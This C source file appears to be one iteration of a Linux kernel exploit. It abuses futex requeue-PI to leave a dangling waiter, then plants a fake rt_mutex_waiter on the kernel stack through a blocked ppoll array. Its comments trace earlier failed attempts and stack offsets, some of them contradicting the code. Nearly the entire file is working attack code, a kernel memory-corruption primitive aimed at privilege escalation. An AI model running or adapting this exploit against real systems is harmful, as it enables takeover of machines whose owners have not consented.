/* Fix the timing error behind six failed rounds.
 *
 * Every previous attempt triggered the walk AFTER T's stamping syscall had
 * returned, i.e. after its frame was popped.  The stack bytes only reliably
 * hold our data WHILE the syscall is still executing -- that is exactly the
 * "MCAST copy done, syscall not yet exited" window the reference talks about.
 *
 * Make the window unbounded instead of racing it:
 *   - T enters poll() on a pipe read-end that nobody writes to, so do_sys_poll
 *     BLOCKS with the 30 pollfd's already copied onto its stack at
 *     T-stack 0x3b28..0x3c18, which includes waiter base 0x3bf0 (index 25).
 *   - main then triggers sched_setattr(T) while T is still inside poll.
 *
 * If the carrier reaches the waiter, the chain walk must read our marker.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <asm-generic/unistd.h>
#include <time.h>
#include <unistd.h>

#ifndef SCHED_NORMAL
#define SCHED_NORMAL 0
#endif

static long futex6(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(__NR_futex, u, op, v, t, u2, v3); }

static uint32_t *inner, *park, *target;
static volatile int g_tid, g_ready, g_back, g_inpoll;
static int g_pipe[2];
static uint64_t g_mark;
static int g_slot = 31;

static void *thread_T(void *p)
{
    (void)p;
    g_tid = (int)syscall(__NR_gettid);
    *inner = 0;
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    g_ready = 1;

    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += 1;
    futex6(park, FUTEX_WAIT_REQUEUE_PI | FUTEX_CLOCK_REALTIME, 0, &ts, target, 0);
    g_back = 1;

    struct pollfd fds[64];
    for (int i = 0; i < 64; i++) {
        fds[i].fd = -1;
        fds[i].events = 0;
        fds[i].revents = 0;
    }
    uint64_t *w = (uint64_t *)fds;
    /* waiter base is do_sys_poll's array start + 0xc8.  ppoll's larger caller
     * frame pushes the array 0x40 lower than poll's, and glibc's __NR_ppoll
     * path adds another slot, so the effective index shifts; sweep it with
     * argv[2] (slot) so one boot can try any alignment. */
    int slot = g_slot;
    w[slot]     = g_mark;    /* waiter+0x00 tree_entry.__rb_parent_color */
    w[slot + 1] = 0;         /* waiter+0x08 rb_right */
    w[slot + 2] = 0;         /* waiter+0x10 rb_left */
    printf("[ws] using slot %d (waiter base), marker=%#llx\n", slot,
           (unsigned long long)g_mark);
    fflush(stdout);

    /* block inside poll so the stack copy stays live */
    fds[0].fd = g_pipe[0];
    fds[0].events = POLLIN;
    /* NOTE: this flag is set BEFORE the syscall, so main must not trust it as
     * "T is inside ppoll".  It only means "T is about to".  Main additionally
     * sleeps to let the syscall actually be entered. */
    g_inpoll = 1;

    /* Must use __NR_poll DIRECTLY: glibc's poll() is implemented on top of
     * ppoll, whose extra frame (0x90 vs 0x50) shifts do_sys_poll's 240-byte
     * stack array down by 0x40, so it stops just short of the waiter at
     * stack+0x3bf0.  With __NR_poll the array spans +0x3b28..+0x3c18 and
     * DOES cover it. */

    /* __NR_poll (1068) is ENOSYS on this build.  Fall back to ppoll, whose
     * do_sys_poll frame sits 0x40 lower, so shift the payload 8 slots to keep
     * the same absolute stack target. */
    /* NULL timeout => block forever, so the stamped array stays on the stack
     * for as long as we need.  (A zero timespec returns immediately and the
     * frame is gone before the walk runs -- that was bug #3.) */
    long pr = syscall(__NR_ppoll, fds, 64, NULL, NULL, 0);
    printf("[ws] raw poll returned %ld errno=%d\n", pr, errno);
    fflush(stdout);
    printf("[ws] T left poll\n");
    fflush(stdout);
    return NULL;
}

static void *owner(void *p)
{
    (void)p;
    *target = 0;
    futex6(target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    usleep(20000);
    futex6(inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    return NULL;
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    g_mark = (argc > 1) ? strtoull(argv[1], NULL, 0) : 0xdead0000dead0000ULL;
    if (pipe(g_pipe) != 0) { printf("[ws] pipe failed\n"); return 1; }

    void *pg = mmap(NULL, 4096, PROT_READ|PROT_WRITE, MAP_SHARED|MAP_ANONYMOUS, -1, 0);
    inner = pg; park = inner + 1; target = inner + 2;

    pthread_t t, o;
    pthread_create(&t, NULL, thread_T, NULL);
    while (!g_ready) sched_yield();
    pthread_create(&o, NULL, owner, NULL);
    usleep(40000);

    long r = futex6(park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, target, *park);
    printf("[ws] requeue=%ld errno=%d\n", r, errno);
    for (int i = 0; i < 800 && !g_inpoll; i++)
        usleep(5000);
    /* g_inpoll is set just BEFORE the syscall; give T time to actually enter
     * the kernel and block inside ppoll so its 240-byte stack array is live. */
    usleep(200000);
    printf("[ws] T in poll=%d (waited 200ms for the syscall to block)\n", g_inpoll);
    fflush(stdout);

    struct { uint32_t size, pol; uint64_t fl; int32_t nice; uint32_t prio;
             uint64_t rt, dl, per; } a;
    memset(&a, 0, sizeof a);
    a.size = sizeof a; a.pol = SCHED_NORMAL; a.nice = 19;
    errno = 0;
    long sr = syscall(__NR_sched_setattr, g_tid, &a, 0);
    printf("[ws] sched_setattr -> %ld errno=%d\n", sr, errno);
    printf("[ws] RETURNED\n");
    fflush(stdout);
    return 0;
}
